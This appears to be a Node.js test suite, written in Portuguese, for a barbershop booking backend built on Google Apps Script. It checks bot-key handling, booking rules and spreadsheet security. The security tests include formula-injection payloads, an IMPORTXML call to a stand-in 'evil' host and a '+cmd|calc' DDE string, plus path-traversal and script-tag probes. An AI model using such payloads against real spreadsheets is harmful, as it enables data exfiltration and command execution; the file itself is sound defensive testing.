/*
 * codigo-gs.test.js — o planilha/Codigo.gs de verdade, rodando num sandbox
 * com SpreadsheetApp de mentira (testes/apps-script-falso.js). Sem Google.
 */
'use strict';

const { test, describe } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const path = require('path');

const { criarPlanilhaPronta } = require('./apps-script-falso');

/** Uma data daqui a N dias, em SP (o barbeiro de teste atende todos os dias). */
function diaFuturo(n) {
  const f = new Intl.DateTimeFormat('en-CA', { timeZone: 'America/Sao_Paulo', year: 'numeric', month: '2-digit', day: '2-digit' });
  return f.format(new Date(Date.now() + n * 86400000));
}

const FONTE = fs.readFileSync(path.join(__dirname, '..', 'planilha', 'Codigo.gs'), 'utf8');

describe('uma barbearia só, sem slug', () => {
  test('nenhuma ação lê slug nem o parâmetro b', () => {
    const codigo = FONTE.replace(/\/\*[\s\S]*?\*\//g, '').replace(/\/\/.*$/gm, '');
    assert.doesNotMatch(codigo, /slug/i);
    assert.doesNotMatch(codigo, /\bp\.b\b|\[['"]b['"]\]|parameter\.b\b/);
  });

  test('b residual é aceito e ignorado, por GET e por POST', () => {
    const gs = criarPlanilhaPronta();
    const sem = gs.get({ acao: 'barbearia' });
    for (const b of ['minha-loja', '', 'outra-loja', '../../x', '<script>']) {
      assert.deepEqual(gs.get({ acao: 'barbearia', b }), sem);
      assert.deepEqual(gs.post({ acao: 'barbearia', b }), sem);
    }
    assert.deepEqual(gs.post({ acao: 'barbearia', b: { slug: 'x' } }), sem);
    assert.equal(sem.ok, true);
    assert.equal(sem.barbearia.nome, 'Barbearia Única');
  });

  test('reservar com b residual funciona igual', () => {
    const gs = criarPlanilhaPronta();
    const r = gs.post({ acao: 'reservar', b: 'loja-antiga', data: diaFuturo(2), hora: '10:00', apelido: 'Ana', telefone: '11988887777', origem: 'whatsapp' });
    assert.equal(r.ok, true, JSON.stringify(r));
    assert.equal(r.reserva.barbeiro, 'Zé');
  });

  test('usa a única linha ativa; inativa não conta', () => {
    const gs = criarPlanilhaPronta();
    gs.ctx.adicionar('Barbearias', { id: 'bb0', nome: 'Loja Velha', ativo: 'não' });
    assert.equal(gs.post({ acao: 'barbearia' }).barbearia.nome, 'Barbearia Única');
  });

  test('duas linhas ativas = erro claro, nunca escolhe uma ao acaso', () => {
    const gs = criarPlanilhaPronta();
    gs.ctx.adicionar('Barbearias', { id: 'bb2', nome: 'Segunda', ativo: 'sim' });
    const r = gs.post({ acao: 'barbearia' });
    assert.equal(r.ok, false);
    assert.match(r.erro, /mais de uma barbearia ativa/);
  });

  test('nenhuma linha ativa = erro claro', () => {
    const gs = criarPlanilhaPronta();
    gs.abas.Barbearias.linhas[1][5] = 'não';
    assert.match(gs.post({ acao: 'barbearia' }).erro, /Nenhuma barbearia ativa/);
  });
});

describe('ações do bot', () => {
  test('agendar, consultar, remarcar e cancelar pelo POST com a chave', () => {
    const gs = criarPlanilhaPronta();
    const tel = '5511977776666'; // com 55: a planilha guarda o número nacional
    const r = gs.post({ acao: 'reservar', data: diaFuturo(2), hora: '10:00', apelido: 'Rui', telefone: tel, origem: 'whatsapp' });
    assert.equal(r.ok, true);

    let minhas = gs.post({ acao: 'minhasReservas', telefone: '11977776666', chave: gs.chave });
    assert.equal(minhas.ok, true);
    assert.equal(minhas.reservas.length, 1);
    const id = minhas.reservas[0].id;

    const rem = gs.post({ acao: 'remarcar', id, data: diaFuturo(3), hora: '11:00', apelido: 'Rui', telefone: tel, chave: gs.chave });
    assert.equal(rem.ok, true, JSON.stringify(rem));
    minhas = gs.post({ acao: 'minhasReservas', telefone: tel, chave: gs.chave });
    assert.deepEqual(minhas.reservas.map((x) => x.hora), ['11:00']);

    const can = gs.post({ acao: 'cancelarCliente', id: minhas.reservas[0].id, telefone: tel, chave: gs.chave });
    assert.equal(can.ok, true);
    assert.equal(gs.post({ acao: 'minhasReservas', telefone: tel, chave: gs.chave }).reservas.length, 0);
  });

  test('ações do bot por GET são recusadas (chave nunca na URL)', () => {
    const gs = criarPlanilhaPronta();
    for (const acao of ['minhasReservas', 'remarcar', 'cancelarCliente']) {
      const r = gs.get({ acao, telefone: '11977776666', chave: gs.chave });
      assert.equal(r.ok, false);
      assert.match(r.erro, /POST/);
    }
  });

  test('chave errada ou vazia é recusada sem ecoar a chave', () => {
    const gs = criarPlanilhaPronta();
    for (const chave of ['', 'errada', gs.chave.slice(0, -1), gs.chave + 'x', undefined]) {
      const r = gs.post({ acao: 'minhasReservas', telefone: '11977776666', chave });
      assert.equal(r.ok, false);
      assert.equal(r.erro, 'Chave do bot inválida.');
      assert.ok(!JSON.stringify(r).includes(gs.chave));
    }
  });

  test('cliente não mexe em reserva de outro telefone', () => {
    const gs = criarPlanilhaPronta();
    gs.post({ acao: 'reservar', data: diaFuturo(2), hora: '10:00', apelido: 'Ana', telefone: '11911110000' });
    const id = gs.post({ acao: 'minhasReservas', telefone: '11911110000', chave: gs.chave }).reservas[0].id;
    const r = gs.post({ acao: 'cancelarCliente', id, telefone: '11922220000', chave: gs.chave });
    assert.equal(r.ok, false);
    assert.equal(gs.post({ acao: 'minhasReservas', telefone: '11911110000', chave: gs.chave }).reservas.length, 1);
  });

  test('horário ocupado não é reservado duas vezes', () => {
    const gs = criarPlanilhaPronta();
    const p = { acao: 'reservar', data: diaFuturo(2), hora: '10:00', apelido: 'Ana', telefone: '11911110000' };
    assert.equal(gs.post(p).ok, true);
    assert.equal(gs.post(Object.assign({}, p, { telefone: '11922220000' })).erro, 'Esse horário não está mais disponível.');
  });
});

describe('um agendamento ativo por cliente', () => {
  const JA_TEM = 'Você já tem um horário marcado. Para trocar, é só remarcar.';
  const ativasDo = (gs, tel) => gs.post({ acao: 'minhasReservas', telefone: tel, chave: gs.chave }).reservas;

  test('reservar recusa o segundo agendamento, com ou sem 55, por qualquer origem', () => {
    const gs = criarPlanilhaPronta();
    const tel = '11977776666';
    assert.equal(gs.post({ acao: 'reservar', data: diaFuturo(2), hora: '10:00', apelido: 'Rui', telefone: tel, origem: 'whatsapp' }).ok, true);
    for (const [telefone, origem] of [[tel, 'whatsapp'], ['55' + tel, 'whatsapp'], [tel, 'painel'], [tel, 'site']]) {
      const r = gs.post({ acao: 'reservar', data: diaFuturo(3), hora: '11:00', apelido: 'Rui', telefone, origem });
      assert.deepEqual(r, { ok: false, erro: JA_TEM }, origem);
    }
    assert.equal(ativasDo(gs, tel).length, 1);
  });

  test('outro telefone reserva normalmente; depois de cancelar, o cliente pode marcar de novo', () => {
    const gs = criarPlanilhaPronta();
    const tel = '11977776666';
    gs.post({ acao: 'reservar', data: diaFuturo(2), hora: '10:00', apelido: 'Rui', telefone: tel });
    assert.equal(gs.post({ acao: 'reservar', data: diaFuturo(2), hora: '10:30', apelido: 'Ana', telefone: '11911110000' }).ok, true);
    gs.post({ acao: 'cancelarCliente', id: ativasDo(gs, tel)[0].id, telefone: tel, chave: gs.chave });
    assert.equal(gs.post({ acao: 'reservar', data: diaFuturo(4), hora: '10:00', apelido: 'Rui', telefone: tel }).ok, true);
    assert.equal(ativasDo(gs, tel).length, 1);
  });

  test('reserva passada não trava um novo agendamento', () => {
    const gs = criarPlanilhaPronta();
    const tel = '11977776666';
    gs.ctx.adicionar('Reservas', { id: 'velha', barbeiroId: 'br1', telefone: tel, apelido: 'Rui', data: diaFuturo(-3), hora: '10:00', status: 'confirmado' });
    assert.equal(gs.post({ acao: 'reservar', data: diaFuturo(2), hora: '10:00', apelido: 'Rui', telefone: tel }).ok, true);
  });

  test('remarcar segue funcionando (mesmo dia e outro dia) e nunca deixa duas ativas', () => {
    const gs = criarPlanilhaPronta();
    const tel = '11977776666';
    gs.post({ acao: 'reservar', data: diaFuturo(2), hora: '10:00', apelido: 'Rui', telefone: tel });
    let id = ativasDo(gs, tel)[0].id;
    let rem = gs.post({ acao: 'remarcar', id, data: diaFuturo(2), hora: '15:00', apelido: 'Rui', telefone: tel, chave: gs.chave });
    assert.equal(rem.ok, true, JSON.stringify(rem));
    assert.deepEqual(ativasDo(gs, tel).map((x) => x.data + ' ' + x.hora), [diaFuturo(2) + ' 15:00']);
    id = ativasDo(gs, tel)[0].id;
    rem = gs.post({ acao: 'remarcar', id, data: diaFuturo(5), hora: '09:00', apelido: 'Rui', telefone: tel, chave: gs.chave });
    assert.equal(rem.ok, true, JSON.stringify(rem));
    assert.deepEqual(ativasDo(gs, tel).map((x) => x.data + ' ' + x.hora), [diaFuturo(5) + ' 09:00']);
  });
});

describe('segurança da planilha', () => {
  test('apelido com fórmula vira texto puro na célula', () => {
    const gs = criarPlanilhaPronta();
    gs.post({ acao: 'reservar', data: diaFuturo(2), hora: '10:00', apelido: '=IMPORTXML("http://evil";"//a")', telefone: '11911110000' });
    gs.post({ acao: 'reservar', data: diaFuturo(2), hora: '10:30', apelido: '+cmd|calc', telefone: '11911110001' });
    const celulas = gs.abas.Reservas.linhas.slice(1).flat().concat(gs.abas.Clientes.linhas.slice(1).flat()).map(String);
    assert.ok(celulas.length > 0);
    for (const c of celulas) assert.doesNotMatch(c, /^[=+\-@]/, c);
  });

  test('erro inesperado não vaza detalhe interno', () => {
    const gs = criarPlanilhaPronta();
    delete gs.abas.Reservas; // simula aba apagada
    gs.ctx.SpreadsheetApp.getActive = () => ({ getSheetByName: (n) => gs.abas[n] || null });
    const r = gs.post({ acao: 'barbearia' });
    assert.equal(r.ok, false);
    assert.equal(r.erro, 'Erro interno na planilha.');
    assert.ok(gs.registros.erros.some((e) => /Reservas/.test(e)), 'detalhe fica só no log do Apps Script');
  });

  test('JSON inválido no POST não quebra', () => {
    const gs = criarPlanilhaPronta();
    assert.deepEqual(gs.post('{quebrado'), { ok: false, erro: 'JSON inválido.' });
    assert.equal(gs.post('[1,2]').ok, false);
  });

  test('data e hora inválidas são recusadas com mensagem própria', () => {
    const gs = criarPlanilhaPronta();
    assert.equal(gs.post({ acao: 'reservar', data: 'amanhã', hora: '10:00', apelido: 'A', telefone: '11911110000' }).erro, 'Data inválida.');
    assert.equal(gs.post({ acao: 'livres', data: '../x' }).erro, 'Data inválida.');
  });

  test('cadastrar() não escreve a chave no log', () => {
    const gs = criarPlanilhaPronta();
    gs.ctx.CADASTRO.barbeiro.senha = 'senha-forte-123';
    gs.ctx.cadastrar();
    assert.ok(gs.registros.logger.length > 0);
    assert.ok(gs.registros.logger.every((l) => !l.includes(gs.chave)));
  });

  test('chaveBot gerada tem 64 caracteres hex', () => {
    assert.match(criarPlanilhaPronta().chave, /^[0-9a-f]{64}$/);
  });

  test('"hoje" vem de America/Sao_Paulo, não do fuso do script', () => {
    assert.match(FONTE, /var FUSO = 'America\/Sao_Paulo'/);
    assert.doesNotMatch(FONTE, /getScriptTimeZone/);
    const gs = criarPlanilhaPronta();
    const hoje = new Intl.DateTimeFormat('en-CA', { timeZone: 'America/Sao_Paulo', year: 'numeric', month: '2-digit', day: '2-digit' }).format(new Date());
    assert.equal(gs.ctx.hojeSP(), hoje);
  });
});
